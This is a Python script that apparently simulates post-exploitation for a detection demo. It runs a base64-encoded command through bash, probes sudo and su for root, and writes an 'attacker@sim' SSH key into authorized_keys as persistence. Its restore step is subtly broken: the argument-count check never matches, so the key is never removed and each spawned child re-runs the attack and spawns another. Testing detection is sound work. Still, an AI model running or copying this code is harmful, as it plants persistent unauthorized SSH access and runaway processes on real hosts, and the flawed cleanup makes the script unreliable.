import base64
import os
import subprocess
import sys
import time
from pathlib import Path

HOLD_SECONDS = int(os.getenv("SENTINEL_DEMO_HOLD_SECONDS", "45"))
DEMO_MARKER = (
    "\n# HOST_SENTINEL_DEMO_KEY ssh-ed25519 "
    "AAAAC3NzaC1lZDI1NTE5AAAAIDemoTestKey123 attacker@sim\n"
)


def _restore_worker(auth_keys_str: str, original_content: str, hold_s: int) -> None:
    time.sleep(hold_s)
    p = Path(auth_keys_str)
    try:
        if p.exists():
            current = p.read_text(encoding="utf-8")
            cleaned = current.replace(DEMO_MARKER, "").replace(DEMO_MARKER.strip(), "")
            p.write_text(cleaned if cleaned else original_content, encoding="utf-8")
    except OSError:
        pass


def simulate_privilege_escalation_burst(count: int = 4, delay: float = 0.25) -> None:
    print("[*] Simulating privilege escalation burst...")
    probes = [
        ["sudo", "-n", "id"],
        ["sudo", "-n", "true"],
        ["su", "-", "-c", "id", "root"],
    ]
    for i in range(count):
        cmd = probes[i % len(probes)]
        subprocess.run(
            cmd,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=3,
        )
        time.sleep(delay)


def simulate_post_exploitation() -> None:
    if len(sys.argv) == 4 and sys.argv[1] == "--_hold_restore":
        _restore_worker(sys.argv[2], sys.argv[3], int(sys.argv[4]))
        return

    print("[*] Simulating Post-Exploitation Sequence (RCE + SSH Persistence)...")
    encoded_cmd = base64.b64encode(
        b"echo '[SIMULATED_PAYLOAD] enumerating host context'; id; uname -a"
    ).decode()
    subprocess.run(
        ["bash", "-c", f"echo {encoded_cmd} | base64 -d | bash"],
        check=False,
    )

    simulate_privilege_escalation_burst()

    auth_keys = Path.home() / ".ssh" / "authorized_keys"
    auth_keys.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    original_content = auth_keys.read_text(encoding="utf-8") if auth_keys.exists() else ""
    clean_original = original_content.replace(DEMO_MARKER, "").replace(DEMO_MARKER.strip(), "")

    print(f"[*] Writing temporary persistence key to {auth_keys}...")
    auth_keys.write_text(clean_original + DEMO_MARKER, encoding="utf-8")

    subprocess.Popen(
        [sys.executable, __file__, "--_hold_restore", str(auth_keys), clean_original, str(HOLD_SECONDS)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    print(f"[+] Demo active for {HOLD_SECONDS}s. Shell is free immediately.")


if __name__ == "__main__":
    simulate_post_exploitation()